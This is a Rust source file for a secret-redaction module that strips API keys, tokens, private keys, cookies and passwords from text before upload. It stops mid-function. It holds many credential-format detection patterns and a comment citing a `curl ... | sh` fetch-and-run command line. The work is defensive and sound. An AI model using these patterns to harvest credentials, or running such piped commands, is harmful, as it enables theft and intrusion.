//! Removes secrets from everything that leaves the machine: uploads, and (through
//! `sf-check --redact`, cli/src/sync/redact.ts) what sf's Node side sends. The rules
//! are JavaScript's regular expressions, to the letter (lookbehind, `\s`, `\w`,
//! UTF-16 lengths; see js.rs): what they match decides what is stored, so a
//! change to it raises REDACT_VERSION.
//!
//! JavaScript's rules use lookbehind, which Rust's regex has not got. A rule
//! like `(?<=PREFIX)VALUE` is run the way JavaScript runs it: every place where
//! some match of PREFIX ends (found in one pass with an overlapping DFA search)
//! is a place VALUE may start, tried left to right. The VALUE parts are short
//! character runs, matched by hand below with their lookaheads.
//!
//! Every rule reads the text as it was written, and what they all found is
//! replaced at the end. A rule that read the text another had already marked
//! could lose what it goes by: with a `.env` value of `postgres` marked, a URL
//! has no scheme to know its password by. Then they read it once more with what
//! was found blanked out, so that a value which holds a known secret is still
//! taken whole.

use crate::js::{is_ws, len16, WS};
use regex::Regex;
use regex_automata::hybrid::dfa::{Cache, OverlappingState, DFA};
use regex_automata::{Input, MatchKind};
use serde_json::{Map, Value};
use std::cell::RefCell;
use std::collections::HashMap;
use std::io::{self, ErrorKind};

/// Raised whenever the rules find more, so that what was uploaded with older
/// rules is uploaded again (sync-state.json records it).
pub const REDACT_VERSION: &str = "r11";

#[allow(clippy::large_enum_variant)] // there are three dozen of them
enum Rule {
    Plain(Regex),
    Behind { prefix: DFA, cache: RefCell<Cache>, value: fn(&str, usize) -> Option<usize> },
    /// A private key, by the lines that begin and end one (`keys`).
    Key(Regex),
}

struct Pattern {
    name: &'static str,
    rule: Rule,
    hint: Regex,
}

/// A stretch of the text that a rule found.
struct Hit {
    start: usize,
    end: usize,
    name: &'static str,
    /// The rule's place in the list: of two that found the same stretch, the earlier one names it.
    rank: usize,
}

fn plain(name: &'static str, re: &str, hint: &str) -> Pattern {
    Pattern { name, rule: Rule::Plain(Regex::new(re).unwrap()), hint: Regex::new(hint).unwrap() }
}

/// JavaScript's /i without the u flag folds ASCII letters only; Rust's (?i) also
/// folds ſ to s and K (Kelvin) to k. So a leading (?i) is spelled out: every
/// ASCII letter becomes [xX], and a class with a-z or A-Z gets the other range.
fn ascii_ci(p: &str) -> String {
    let Some(p) = p.strip_prefix("(?i)") else { return p.to_string() };
    let mut out = String::new();
    let mut chars = p.chars().peekable();
    let mut class = String::new();
    let mut in_class = false;
    while let Some(c) = chars.next() {
        if c == '\\' {
            let n = chars.next().unwrap();
            if in_class { class.push(c); class.push(n) } else { out.push(c); out.push(n) }
            continue;
        }
        if in_class {
            if c == ']' && !class.is_empty() && class != "^" {
                if class.contains("a-z") && !class.contains("A-Z") { class.push_str("A-Z"); }
                if class.contains("A-Z") && !class.contains("a-z") { class.push_str("a-z"); }
                out.push('[');
                out.push_str(&class);
                out.push(']');
                class.clear();
                in_class = false;
            } else {
                class.push(c);
            }
            continue;
        }
        match c {
            '[' => in_class = true,
            '(' if chars.peek() == Some(&'?') => {
                // (?:, (?-u:\b): copied up to the colon
                out.push(c);
                while let Some(&n) = chars.peek() {
                    out.push(n);
                    chars.next();
                    if n == ':' { break; }
                }
            }
            c if c.is_ascii_alphabetic() => out.push_str(&format!("[{}{}]", c.to_ascii_lowercase(), c.to_ascii_uppercase())),
            c => out.push(c),
        }
    }
    out
}

fn behind(name: &'static str, prefix: &str, value: fn(&str, usize) -> Option<usize>, hint: &str) -> Pattern {
    let prefix = ascii_ci(prefix).replace(r"\s", &format!("[{WS}]"));
    let dfa = DFA::builder().configure(DFA::config().match_kind(MatchKind::All)).build(&prefix).unwrap();
    let cache = RefCell::new(dfa.create_cache());
    Pattern { name, rule: Rule::Behind { prefix: dfa, cache, value }, hint: Regex::new(hint).unwrap() }
}

// ---- VALUE parts of the lookbehind rules; each returns where the match ends ----

/// The end of the longest run from `at` of chars passing `ok`, and its length in UTF-16 units.
fn run(s: &str, at: usize, ok: impl Fn(char) -> bool) -> (usize, usize) {
    let mut end = at;
    let mut n = 0;
    for c in s[at..].chars() {
        if !ok(c) {
            break;
        }
        end += c.len_utf8();
        n += c.len_utf16();
    }
    (end, n)
}

fn alnum(c: char) -> bool {
    c.is_ascii_alphanumeric()
}

/// Up to the `@` before the host. A password may have an `@` in it, though it should be written `%40`: the last
/// one before the path counts. One with a `/` in it (`v_url_slash`) is looked for only where no web address can be meant.
fn v_url_password(s: &str, at: usize) -> Option<usize> {
    let (mut end, _) = run(s, at, |c| !is_ws(c) && !matches!(c, '@' | '/' | '"' | '\''));
    if !s[end..].starts_with('@') {
        return None;
    }
    let (stop, _) = run(s, end, |c| !is_ws(c) && !matches!(c, '/' | '?' | '#' | '\\' | '"' | '\'' | '`'));
    end += s[end..stop].rfind('@').unwrap_or(0);
    (len16(&s[at..end]) >= 3).then_some(end)
}

/// The same with a `/` in it. After a host stands its port, `redis://cache:6379/a@b`, and that is no password.
fn v_url_slash(s: &str, at: usize) -> Option<usize> {
    let (end, n) = run(s, at, |c| !is_ws(c) && !matches!(c, '@' | '"' | '\'' | '`'));
    let first = s[at..end].split(['/', '\\']).next().unwrap_or("");
    let port = first.is_empty() || first.starts_with(['$', '{', '<']) || first.bytes().all(|c| c.is_ascii_digit());
    (n >= 3 && !port && s[end..].starts_with('@')).then_some(end)
}

/// A token in place of the name, `https://TOKEN@host`: 20 or more [A-Za-z0-9_-] with a digit.
fn v_url_token(s: &str, at: usize) -> Option<usize> {
    let (end, n) = run(s, at, |c| alnum(c) || matches!(c, '_' | '-'));
    let host = s[end..].starts_with('@') || s[end..].starts_with(":@");
    (n >= 20 && host && s[at..end].bytes().any(|c| c.is_ascii_digit())).then_some(end)
}

/// `[A-Za-z0-9/+]{40}`
fn v_aws_secret(s: &str, at: usize) -> Option<usize> {
    let b = s.as_bytes();
    let ok = (0..40).all(|i| b.get(at + i).is_some_and(|&c| c.is_ascii_alphanumeric() || c == b'/' || c == b'+'));
    ok.then_some(at + 40)
}

/// `[A-Za-z0-9+/=]{20,}`
fn v_azure(s: &str, at: usize) -> Option<usize> {
    let (end, n) = run(s, at, |c| alnum(c) || matches!(c, '+' | '/' | '='));
    (n >= 20).then_some(end)
}

/// `(?=[A-Za-z0-9._~+/=-]*\d)[A-Za-z0-9._~+/=-]{16,}`
fn v_bearer(s: &str, at: usize) -> Option<usize> {
    let (end, n) = run(s, at, |c| alnum(c) || matches!(c, '.' | '_' | '~' | '+' | '/' | '=' | '-'));
    (n >= 16 && s[at..end].bytes().any(|c| c.is_ascii_digit())).then_some(end)
}

/// Base64 of `name:password`.
fn v_registry(s: &str, at: usize) -> Option<usize> {
    let (end, _) = run(s, at, |c| alnum(c) || matches!(c, '+' | '/' | '='));
    let said = String::from_utf8(unbase64(&s[at..end], 1000)?).ok()?;
    said.split_once(':').is_some_and(|(name, password)| !name.is_empty() && password.len() >= 3 && !said.contains(char::is_control)).then_some(end)
}

/// `[A-Za-z0-9+/]{8,}={0,2}`
fn v_basic(s: &str, at: usize) -> Option<usize> {
    let (end, n) = run(s, at, |c| alnum(c) || matches!(c, '+' | '/'));
    if n < 8 {
        return None;
    }
    let pad = s[end..].bytes().take(2).take_while(|&c| c == b'=').count();
    Some(end + pad)
}

/// A quote that ends a value inside a string of JSON has backslashes before it. They
/// belong to the quote: taken with the value, what is left would no longer be JSON.
fn before_quote(s: &str, at: usize, end: usize) -> usize {
    if !s[end..].starts_with(['"', '\'']) {
        return end;
    }
    at + s[at..end].trim_end_matches('\\').len()
}

/// The name a value stands under: the word before the `=`, `:` or blank, and the quotes, in front of `at`.
fn name_before(s: &str, at: usize) -> &str {
    let between = |c: char| is_ws(c) || matches!(c, '"' | '\'' | '\\' | '=' | ':' | '>');
    let head = s[..at].trim_end_matches(between);
    let head = head.strip_suffix("\\u003d").or(head.strip_suffix("\\u003D")).map_or(head, |h| h.trim_end_matches(between));
    let before = head.trim_end_matches(|c: char| c.is_ascii_alphanumeric() || c == '_' || c == '-');
    &head[before.len()..]
}

/// Whether a value looks like a folder or a variable that names one.
fn path_like(v: &str) -> bool {
    let drive = v.as_bytes().first().is_some_and(u8::is_ascii_alphabetic) && (v[1..].starts_with(":\\") || v[1..].starts_with(":/"));
    drive || ["/", "~", "./", "../", "$", "%", "\\"].iter().any(|p| v.starts_with(p))
}

fn ends_pwd(name: &str) -> bool {
    name.len() >= 3 && name.as_bytes()[name.len() - 3..].eq_ignore_ascii_case(b"pwd")
}

/// What stands under PWD is the working folder far more often than a password.
fn pwd_path(s: &str, at: usize) -> bool {
    path_like(&s[at..]) && ends_pwd(name_before(s, at))
}

/// `(?!-)[^\s"'`]{6,}`
fn v_flag(s: &str, at: usize) -> Option<usize> {
    if s[at..].starts_with('-') {
        return None;
    }
    let (end, _) = run(s, at, |c| !is_ws(c) && !matches!(c, '"' | '\'' | '`'));
    let end = before_quote(s, at, end);
    (len16(&s[at..end]) >= 6 && !pwd_path(s, at)).then_some(end)
}

/// `(?!\d+\b)[^\s"'`,;]{8,}`
fn v_assignment(s: &str, at: usize) -> Option<usize> {
    let digits = s[at..].bytes().take_while(u8::is_ascii_digit).count();
    if digits > 0 {
        let next = s.as_bytes().get(at + digits);
        if !next.is_some_and(|&c| c.is_ascii_alphanumeric() || c == b'_') {
            return None;
        }
    }
    if s[at..].starts_with("$(") {
        return None; // the output of a command: whoever approves it has to see which
    }
    let end = sentence(s, at).unwrap_or_else(|| run(s, at, |c| !is_ws(c) && !matches!(c, '"' | '\'' | '`' | ',' | ';')).0);
    let end = before_quote(s, at, end);
    (len16(&s[at..end]) >= 8).then_some(end)
}

/// The end of a password in quotes with blanks in it, as a passphrase has: the same quote again on its line.
/// Only under a name that ends in the word: `passwordLabel: "Your password here"` is text. And not from a quote that
/// closes, as in `echo "password="; curl ... | sh; echo "ok"`: what runs there has to be seen.
fn sentence(s: &str, at: usize) -> Option<usize> {
    let quote = s[..at].chars().next_back().filter(|c| matches!(c, '"' | '\''))?;
    let name = name_before(s, at).to_ascii_lowercase();
    if !["password", "passwd", "passphrase", "pass_phrase", "pass-phrase"].iter().any(|n| name.ends_with(n)) {
        return None;
    }
    let (end, _) = run(s, at, |c| c != quote && c != '\n' && c != '\r');
    let command = s[at..].starts_with(is_ws) || s[at..end].contains(['|', ';', '&', '(', ')', '<', '>', '`']);
    (s[end..].starts_with(quote) && !command).then_some(end)
}

/// As `v_assignment`, under PASS or PWD.
fn v_pass(s: &str, at: usize) -> Option<usize> {
    v_assignment(s, at).filter(|_| !pwd_path(s, at))
}

/// A cookie's value, `[^\s;,"'\\]{8,}`, but not what stands under one of a cookie's own settings.
fn v_cookie(s: &str, at: usize) -> Option<usize> {
    let (end, n) = run(s, at, |c| !is_ws(c) && !matches!(c, ';' | ',' | '"' | '\'' | '\\'));
    let setting = || ["path", "domain", "expires", "max-age", "samesite", "priority"].iter().any(|a| name_before(s, at).eq_ignore_ascii_case(a));
    (n >= 8 && !setting()).then_some(end)
}

/// How far back or forth a quote is looked for around a password on a command line.
const ARGUMENT: usize = 1000;

/// A password given to a command: up to the quote its argument began with, else to the next blank.
fn v_arg(s: &str, at: usize) -> Option<usize> {
    let b = s.as_bytes();
    // The quote the argument began with: `-u "name:` has it before the name.
    let opened = b[..at].iter().rev().take(ARGUMENT).find(|&&c| matches!(c, b'"' | b'\'' | b' ' | b'\t' | b'\n' | b'\r'));
    // Where that quote comes again on the same line; a line break may be written out (`\n`).
    let closed = opened.filter(|&&q| q == b'"' || q == b'\'').and_then(|&q| {
        let n = b[at..].iter().take(ARGUMENT).position(|&c| c == q || c == b'\n' || c == b'\r')?;
        (b[at + n] == q && !b[at..at + n].windows(2).any(|w| w == b"\\n" || w == b"\\r")).then_some(at + n)
    });
    let end = closed.unwrap_or_else(|| run(s, at, |c| !is_ws(c) && !matches!(c, '"' | '\'' | '`')).0);
    let end = before_quote(s, at, end);
    let value = &s[at..end];
    if value.starts_with("$(") {
        return None; // as v_assignment
    }
    // `-p 8080:80` gives a port, where another command takes a password.
    let ports = value.contains(':') && value.bytes().all(|c| c.is_ascii_digit() || c == b'.' || c == b':');
    (!value.is_empty() && !ports).then_some(end)
}

/// What the name of a secret contains, whatever is around it.
const SECRET_NAME: &str = r"[A-Za-z0-9_-]*(?:PASSWORD|PASSWD|PASS[_-]?PHRASE|SECRET|TOKEN|API[_-]?KEY|(?:ACCESS|PRIVATE|SIGNING|ENCRYPTION|MASTER)[_-]?KEY|CREDENTIALS?)[A-Za-z0-9_-]*";

fn patterns() -> Vec<Pattern> {
    // \b in JavaScript (without the u flag) is ASCII.
    let b = r"(?-u:\b)";
    // A quote has backslashes before it inside a string of JSON, and some who write JSON write `=` as \u003d.
    let quote = r#"\\*["']"#;
    let eq = r"(?:[=:]|\\u003[dD])";
    // The rest of one command: to the end of its line (a line break may be written out, `\n`), or to the
    // `|`, `;` or `&` that begins another command, unless that stands in quotes.
    let args = r#"(?:[^\n\r|;&"'\\]|\\[^nr]|"(?:[^"\n\r\\]|\\[^nr])*"|'(?:[^'\n\r\\]|\\[^nr])*')*"#;
    // Where a command's name may stand.
    let command = r#"(?:^|[\s;&|(`'"]|/bin/)"#;
    // A Discord token begins with its owner's number in base64, and three digits in base64 are these four.
    let digits = "[MNO][DTjz][AEIMQUYcgk][wxyz0-5]";
    vec![
        Pattern {
            name: "private_key",
            rule: Rule::Key(Regex::new(r"-----(?:BEGIN|END) [A-Z ]*PRIVATE KEY(?: BLOCK)?-----").unwrap()),
            hint: Regex::new("PRIVATE KEY").unwrap(),
        },
        plain("aws_key", &format!(r"{b}(?:AKIA|ASIA)[0-9A-Z]{{16}}{b}"), "AKIA|ASIA"),
        plain("github_token", &format!(r"{b}(?:gh[pousr]_[A-Za-z0-9]{{36,}}|github_pat_[A-Za-z0-9_]{{40,}}){b}"), "gh[pousr]_|github_pat_"),
        plain("gitlab_token", &format!(r"{b}gl(?:pat|rt|dt|ptt|ft|soat|cbt|imt|agent|oas|ffct)-[A-Za-z0-9_-]{{20,}}"), "gl[a-z]{2,5}-"),
        plain("anthropic_key", &format!(r"{b}sk-ant-[A-Za-z0-9_-]{{20,}}"), "sk-ant-"),
        plain("openai_key", &format!(r"{b}sk-(?:proj-|svcacct-|admin-)?[A-Za-z0-9_-]{{32,}}"), "sk-"),
        plain("supabase_key", &format!(r"{b}(?:sb_secret_[A-Za-z0-9_-]{{16,}}|sbp_[A-Za-z0-9_]{{32,}})"), "sb_secret_|sbp_"),
        plain("sf_token", &format!(r"{b}sft_[A-Za-z0-9_-]{{32,}}"), "sft_"),
        plain("slack_token", &format!(r"{b}(?:xox[abposre]|xapp)-[A-Za-z0-9-]{{10,}}"), "xox[abposre]-|xapp-"),
        // The address is the secret: whoever has it can post. Its slashes may be written `\/`.
        plain("slack_webhook", &format!(r"{b}https:\\?/\\?/hooks\.slack\.com(?:\\?/[A-Za-z0-9_-]+){{3,}}"), r"hooks\.slack\.com"),
        plain("google_api_key", &format!(r"{b}AIza[0-9A-Za-z_-]{{35}}{b}"), "AIza"),
        plain("google_oauth", &format!(r"{b}(?:ya29\.[A-Za-z0-9_-]{{20,}}|GOCSPX-[A-Za-z0-9_-]{{20,}})"), r"ya29\.|GOCSPX-"),
        plain("stripe_key", &format!(r"{b}(?:sk|rk)_(?:live|test)_[A-Za-z0-9]{{20,}}{b}"), "k_(?:live|test)_"),
        plain("npm_token", &format!(r"{b}npm_[A-Za-z0-9]{{36}}{b}"), "npm_"),
        plain("pypi_token", &format!(r"{b}pypi-[A-Za-z0-9_-]{{50,}}"), "pypi-"),
        plain("huggingface_token", &format!(r"{b}hf_[A-Za-z0-9]{{30,}}{b}"), "hf_"),
        plain("sendgrid_key", &format!(r"{b}SG\.[A-Za-z0-9_-]{{16,}}\.[A-Za-z0-9_-]{{16,}}"), r"SG\."),
        plain("digitalocean_token", &format!(r"{b}do[opr]_v1_[a-f0-9]{{64}}{b}"), "do[opr]_v1_"),
        plain("shopify_token", &format!(r"{b}shp(?:at|ca|pa|ss)_[a-fA-F0-9]{{32}}{b}"), "shp(?:at|ca|pa|ss)_"),
        plain("jwt", &format!(r"{b}eyJ[A-Za-z0-9_-]{{8,}}\.eyJ[A-Za-z0-9_-]{{8,}}\.[A-Za-z0-9_-]{{8,}}"), "eyJ"),
        plain("age_key", &format!(r"{b}AGE-SECRET-KEY-1[A-Z0-9]{{50,}}"), "AGE-SECRET-KEY-1"),
        plain(
            "discord_token",
            &format!(r"{b}(?:{digits}){{5,6}}(?:[MNO][DTjz][AEIMQUYcgk]|[MNO][AQgw])?\.[A-Za-z0-9_-]{{6,7}}\.[A-Za-z0-9_-]{{27,}}"),
            &format!("(?:{digits}){{5}}"),
        ),
        plain("vault_token", &format!(r"{b}hv[sbr]\.[A-Za-z0-9_-]{{24,}}"), r"hv[sbr]\."),
        plain("square_token", &format!(r"{b}sq0(?:atp|csp)-[A-Za-z0-9_-]{{22,}}"), "sq0(?:atp|csp)-"),
        plain("twilio_key", &format!(r"{b}SK[0-9a-f]{{32}}{b}"), "SK[0-9a-f]"),
        plain("databricks_token", &format!(r"{b}dapi[0-9a-f]{{32}}(?:-[0-9]+)?{b}"), "dapi[0-9a-f]"),
        plain("airtable_token", &format!(r"{b}pat[A-Za-z0-9]{{14}}\.[0-9a-f]{{64}}{b}"), r"pat[A-Za-z0-9]{14}\."),
        plain("docker_token", &format!(r"{b}dckr_(?:pat|oat)_[A-Za-z0-9_-]{{20,}}"), "dckr_"),
        plain("tailscale_key", &format!(r"{b}tskey-[a-z]+-[A-Za-z0-9-]{{20,}}"), "tskey-"),
        plain("telegram_token", &format!(r"{b}[0-9]{{8,10}}:AA[A-Za-z0-9_-]{{33}}"), ":AA"),
        // An Azure client secret: three characters, a digit and `Q~`, then 31 or more.
        plain("azure_secret", r"[A-Za-z0-9_~.-]{3}[0-9]Q~[A-Za-z0-9_~.-]{31,}", "Q~"),
        behind("url_password", r#"(?i)[a-z][a-z0-9+.-]*:\\?/\\?/[^\s:/@"']{0,64}:"#, v_url_password, r":\\?/\\?/"),
        behind(
            "url_password",
            r#"(?i)(?:postgres(?:ql)?|mysql|mariadb|mongodb|rediss?|amqps?|mssql|sqlserver|clickhouse)(?:\+[a-z0-9]+)?:\\?/\\?/[^\s:/@"']{0,64}:"#,
            v_url_slash,
            r":\\?/\\?/",
        ),
        behind("url_password", r"(?i)https?:\\?/\\?/", v_url_token, r"(?i)https?:\\?/\\?/"),
        behind("aws_secret", r#"(?i)aws_secret_access_key\s*[=:]\s*["']?"#, v_aws_secret, "(?i)aws_secret_access_key"),
        behind("azure_key", &format!(r"{b}(?:AccountKey|SharedAccessKey)="), v_azure, "AccessKey=|AccountKey="),
        behind("bearer_token", &format!(r"(?i){b}Bearer\s+"), v_bearer, "(?i)bearer"),
        behind("basic_auth", &format!(r#"(?i){b}Authorization\\*["']?\s*[:=]\s*(?:{quote})?Basic\s+"#), v_basic, "(?i)authorization"),
        // A registry's sign-in, in ~/.docker/config.json and .npmrc, and .netrc's.
        behind("registry_auth", &format!(r#"{b}_?auth\\*["']?\s*[:=]\s*(?:{quote})?"#), v_registry, "auth"),
        behind("netrc_password", &format!(r"{b}(?:machine\s+\S+|default)\s+login\s+\S+\s+password\s+"), v_flag, "password"),
        // Any other way of signing a request in, or none named: `Authorization: ApiKey ...`.
        behind(
            "authorization",
            &format!(r#"(?i){b}Authorization\\*["']?\s*[:=]\s*(?:{quote})?(?:[A-Za-z][A-Za-z0-9_-]{{0,31}}[ \t]+)?"#),
            v_bearer,
            "(?i)authorization",
        ),
        // Each `name=` of a Cookie or Set-Cookie header.
        behind(
            "cookie",
            &format!(r#"(?i){b}(?:Set-)?Cookie\\*["']?[ \t]*:[ \t]*(?:{quote})?(?:[^\s=;,"'\\]+(?:=[^\s;,"'\\]*)?;[ \t]*)*[^\s=;,"'\\]+="#),
            v_cookie,
            "(?i)cookie",
        ),
        // Passwords as these commands take them: `curl -u name:PW`, `mysql -pPW`, `sshpass -p PW`,
        // `redis-cli -a PW`, `docker login -p PW`. The name must stand where a command does: after
        // `-I/usr/include/mysql`, `-pthread` is no password.
        behind(
            "command_password",
            &format!(
                r#"{command}(?:curl(?:\.exe)?[ \t](?:{args}[ \t])?(?:-[A-Za-z]*[uU]|--(?:proxy-)?user)(?:[ \t]+|=)?(?:{quote})?[^\s:"'\\\[]+:|(?:mysql|mariadb-?)(?:dump|admin|sh|import|check|show|binlog|pump|slap)?(?:\.exe)?[ \t](?:{args}[ \t])?-p(?:{quote})?|sshpass[ \t]+(?:-[A-OQ-Za-oq-z]+[ \t]+)*-p[ \t]*(?:{quote})?|redis-cli(?:\.exe)?[ \t](?:{args}[ \t])?(?:-a|--pass)(?:[ \t]+|=)(?:{quote})?|(?:docker|podman|nerdctl)[ \t]+login[ \t](?:{args}[ \t])?(?:-p[ \t]*|--password(?:[ \t]+|=))(?:{quote})?)"#
            ),
            v_arg,
            r"curl|mysql|mariadb|sshpass|redis-cli|(?:docker|podman|nerdctl)[ \t]+login",
        ),
        behind(
            "secret_flag",
            r#"(?i)\s--?(?:password|passwd|passphrase|pass|pwd|passin|passout|storepass|keypass|token|api-key|apikey|secret|access-token|auth-token)(?:=|\s+)(?:\\*["'])?"#,
            v_flag,
            "(?i)-(?:pass|pwd|storepass|keypass|token|api-?key|secret|access-token|auth-token)",
        ),
        behind(
            "secret_assignment",
            // `=>` and `:=` only before a quote: `token => token.trim()` is code.
            &format!(r#"(?i){b}{SECRET_NAME}\\*["']?\s*(?:{eq}\s*(?:{quote})?|(?:=>|:=)\s*{quote})"#),
            v_assignment,
            "(?i)PASSWORD|PASSWD|PASS[_-]?PHRASE|SECRET|TOKEN|API[_-]?KEY|(?:ACCESS|PRIVATE|SIGNING|ENCRYPTION|MASTER)[_-]?KEY|CREDENTIAL",
        ),
        // PASS and PWD are also ordinary words (`--- PASS: TestSync`, `first_pass = parse(x)`), so they count
        // as a name only in capitals after an underscore, as a variable is written (`DB_PASS=`), or as the
        // whole word before a value in quotes or directly before `=`.
        behind(
            "secret_assignment",
            &format!(
                r#"{b}(?:[A-Z0-9_]*_(?:PASS|PWD)\\*["']?\s*{eq}\s*(?:{quote})?|(?:[Pp][Aa][Ss][Ss]|[Pp][Ww][Dd])(?:\\*["']?\s*(?:{eq}|=>|:=)\s*{quote}|=|\\u003[dD]))"#
            ),
            v_pass,
            "(?i)pass|pwd",
        ),
    ]
}

impl Pattern {
    /// Adds what the rule finds in `s`. False if the search gave up: the lazy DFA can only fail if told to
    /// give up, which it isn't; if it ever did, nothing of this text is uploaded.
    fn find(&self, s: &str, rank: usize, hits: &mut Vec<Hit>) -> bool {
        if !self.hint.is_match(s) {
            return true;
        }
        let mut hit = |start, end| hits.push(Hit { start, end, name: self.name, rank });
        match &self.rule {
            Rule::Plain(re) => re.find_iter(s).for_each(|m| hit(m.start(), m.end())),
            Rule::Key(marks) => keys(s, marks, hit),
            Rule::Behind { prefix, cache, value } => {
                let cache = &mut cache.borrow_mut();
                let input = Input::new(s);
                let mut state = OverlappingState::start();
                let mut last = 0;
                loop {
                    if prefix.try_search_overlapping_fwd(cache, &input, &mut state).is_err() {
                        return false;
                    }
                    let Some(m) = state.get_match() else { break };
                    let at = m.offset();
                    if at < last {
                        continue;
                    }
                    if let Some(end) = value(s, at) {
                        hit(at, end);
                        last = end;
                    }
                }
            }
        }
        true
    }
}

/// Private keys. Whole, from the line that begins one to the first line after it that ends one, however far.
/// Or without its end, as `head` or shortened output leaves it (`key_cut`). Those lines are found in one pass
/// and paired after it, so a text full of beginnings costs no more than its length, which a search from each
/// of them to the end did.
fn keys(s: &str, marks: &Regex, mut hit: impl FnMut(usize, usize)) {
    let marks: Vec<(usize, usize, bool)> = marks.find_iter(s).map(|m| (m.start(), m.end(), m.as_str().starts_with("-----BEGIN"))).collect();
    let mut ends = marks.iter().filter(|m| !m.2).peekable();
    let mut done = 0;
    for &(start, end, begins) in &marks {
        if !begins || start < done {
            continue;
        }
        while ends.next_if(|e| e.0 < end).is_some() {}
        if let Some(to) = ends.peek().map(|e| e.1).or_else(|| key_cut(s, end)) {
            hit(start, to);
            done = to;
        }
    }
}

/// How many lines like `Proc-Type: 4,ENCRYPTED` a key may begin with, and how long one may be.
const KEY_HEADERS: usize = 20;
const KEY_HEADER: usize = 1000;

/// Where a key without its end stops: after the line breaks, the lines like `Proc-Type: 4,ENCRYPTED`, the
/// full lines of base64 and the piece of a line that follows. A line break may be written out (`\n`).
fn key_cut(s: &str, at: usize) -> Option<usize> {
    let b = s.as_bytes();
    // The end of the line breaks and blanks from `i`.
    let breaks = |mut i: usize| loop {
        match b.get(i).copied() {
            Some(b'\r' | b'\n' | b' ' | b'\t') => i += 1,
            Some(b'\\') if matches!(b.get(i + 1).copied(), Some(b'r' | b'n')) => i += 2,
            _ => return i,
        }
    };
    let mut i = breaks(at);
    if i == at {
        return None;
    }
    for _ in 0..KEY_HEADERS {
        let name = b[i..].iter().take_while(|c| c.is_ascii_alphabetic() || **c == b'-').count();
        if name == 0 || !b[i + name..].starts_with(b": ") {
            break;
        }
        let value = i + name + 2 + b[i + name + 2..].iter().take(KEY_HEADER).take_while(|&&c| c != b'\n' && c != b'\\').count();
        let next = breaks(value);
        if next == value {
            break;
        }
        i = next;
    }
    let mut end = None;
    loop {
        let line = i + b[i..].iter().take_while(|&&c| c.is_ascii_alphanumeric() || matches!(c, b'+' | b'/' | b'=')).count();
        if line - i >= 16 {
            end = Some(line);
        }
        let next = breaks(line);
        if line - i < 40 || next == line {
            return end;
        }
        i = next;
    }
}

struct Literal {
    value: String,
    path_secret: Option<String>,
}

pub struct Redactor {
    /// Longest first: a short one inside a longer one, replaced before it, would leave the rest of the longer readable.
    literals: Vec<Literal>,
    patterns: Vec<Pattern>,
    data_url: Regex,
    secret_name: Regex,
    secret_env: Regex,
    path_env: Regex,
    boring: Regex,
    env_line: Regex,
    quoted: Regex,
    comment: Regex,
}

impl Redactor {
    /// With the values of this process's secret-looking variables.
    pub fn new() -> Self {
        let mut r = Redactor {
            literals: Vec::new(),
            patterns: patterns(),
            // JavaScript's \w is ASCII.
            data_url: Regex::new(r"^data:[A-Za-z0-9_.+-]+/[A-Za-z0-9_.+-]+;base64,[A-Za-z0-9+/=]*$").unwrap(),
            // As in a line of text (`patterns`), and the headers whose whole value is one.
            secret_name: Regex::new(&format!(
                "^(?:{}|[A-Z0-9_]*_(?:PASS|PWD))$",
                ascii_ci(&format!("(?i)(?:{SECRET_NAME}|AUTHORIZATION|(?:SET-)?COOKIES?|PASS|PWD)"))
            ))
            .unwrap(),
            secret_env: Regex::new("(?i)KEY|TOKEN|SECRET|PASS|CREDENTIAL|AUTH|PRIVATE|DSN|COOKIE").unwrap(),
            // Holding a folder affects every session under it. AUTHOR,
            // GOPRIVATE and KEYCLOAK warrant masking in text only.
            path_env: Regex::new(r"(?i)(?:KEY|TOKEN|SECRET|PASS|PASSWORD|PASSWD|PASSPHRASE|CREDENTIAL|DSN|COOKIE|(?:^|_)AUTH)S?[0-9]*(?:_|$)").unwrap(),
            boring: Regex::new(r"(?i)^(true|false|null|undefined|[0-9]+)$").unwrap(),
            env_line: Regex::new(&format!(r"^[{WS}]*(?:export[{WS}]+)?([A-Za-z_][A-Za-z0-9_]*)[{WS}]*=[{WS}]*([^\n\r\u{{2028}}\u{{2029}}]*)$")).unwrap(),
            quoted: Regex::new(&format!("^(?:'([^\n\r\u{2028}\u{2029}]*?)'|\"([^\n\r\u{2028}\u{2029}]*?)\")[{WS}]*(?:#.*)?$")).unwrap(),
            comment: Regex::new(&format!("[{WS}]+#.*$")).unwrap(),
        };
        for (name, value) in crate::shellenv::vars() {
            if !value.is_empty() && r.secret_env.is_match(&name) {
                r.add_literal(&value, &name);
            }
        }
        r
    }

    fn add_literal(&mut self, value: &str, name: &str) {
        if len16(value) < 8 || self.boring.is_match(value) { return }
        let path_secret = self.path_env.is_match(name).then(|| name.to_string());
        self.literal(value.to_string(), path_secret);
        // A tool's arguments can be JSON in a string, and hold JSON in a string themselves.
        let mut inside = value.to_string();
        for _ in 0..2 {
            let json = Value::String(inside).to_string();
            inside = json[1..json.len() - 1].to_string();
            if inside == value { break }
            self.literal(inside.clone(), None);
        }
    }

    fn literal(&mut self, value: String, path_secret: Option<String>) {
        if let Some(lit) = self.literals.iter_mut().find(|l| l.value == value) {
            // The same value may occur under several names in different files.
            if lit.path_secret.is_none() { lit.path_secret = path_secret; }
        } else {
            let at = self.literals.partition_point(|l| l.value.len() >= value.len());
            self.literals.insert(at, Literal { value, path_secret });
        }
    }

    /// Every value of a .env file, without its quotes or the comment after it. Not the name of the folder
    /// it is in (`own`), which is no secret, unless a variable for secrets has it: an app is often named after its
    /// folder, and its sessions' titles would lose what they are about.
    fn add_env_file(&mut self, text: &str, own: &str) {
        for line in text.split('\n').map(|l| l.strip_suffix('\r').unwrap_or(l)) {
            let Some(m) = self.env_line.captures(line) else { continue };
            let name = &m[1];
            let public = |v: &str| v.eq_ignore_ascii_case(own) && !self.secret_env.is_match(name);
            let raw = crate::js::trim(&m[2]);
            let quoted = self.quoted.captures(raw).map(|q| q.get(1).or(q.get(2)).map_or("", |m| m.as_str()));
            let bare = self.comment.replace(raw, "");
            if public(quoted.unwrap_or(&bare)) { continue }
            if let Some(value) = quoted {
                self.add_literal(value, name);
                continue;
            }
            // Readers of .env files differ on whether " #" begins a comment, so the value counts both ways.
            self.add_literal(raw, name);
            self.add_literal(&bare, name);
        }
    }

    /// .env and every .env.<anything> in a session's working folder. An error
    /// when the folder is there but can't be read: its .env values would go up
    /// unredacted, so its sessions wait until it can.
    pub fn add_repo(&mut self, cwd: Option<&str>) -> Result<(), String> {
        let Some(cwd) = cwd else { return Ok(()) };
        let own = std::path::Path::new(cwd).file_name().unwrap_or_default().to_string_lossy();
        for text in repo_env(cwd)? {
